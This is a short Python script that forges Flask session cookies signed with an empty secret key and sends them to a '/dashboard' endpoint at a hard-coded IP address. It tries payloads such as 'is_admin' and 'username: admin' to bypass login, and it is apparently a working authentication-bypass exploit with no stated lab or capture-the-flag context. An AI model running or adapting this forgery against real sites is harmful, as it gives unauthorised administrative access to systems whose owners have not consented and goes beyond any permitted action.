import requests
from flask.sessions import SecureCookieSessionInterface

class App:
    secret_key = ""
    config = {"SECRET_KEY_FALLBACKS": []}

payloads = [
    {"logged_in": True},
    {"authenticated": True},
    {"is_admin": True},
    {"is_authenticated": True},
    {"username": "admin"},
    {"user": "admin"},
    {"role": "admin"},
    {"logged_in": True, "username": "admin"},
    {"authenticated": True, "username": "admin"},
    {"is_admin": True, "username": "admin"},
    {"user_id": 1, "username": "admin"},
    {"uid": "admin", "role": "admin"},
]

serializer = SecureCookieSessionInterface().get_signing_serializer(App())
for payload in payloads:
    cookie = serializer.dumps(payload)
    r = requests.get(
        "http://23.179.17.92:5000/dashboard",
        cookies={"session": cookie},
        allow_redirects=False,
        timeout=5,
    )
    print(payload, r.status_code, r.headers.get("Location"))
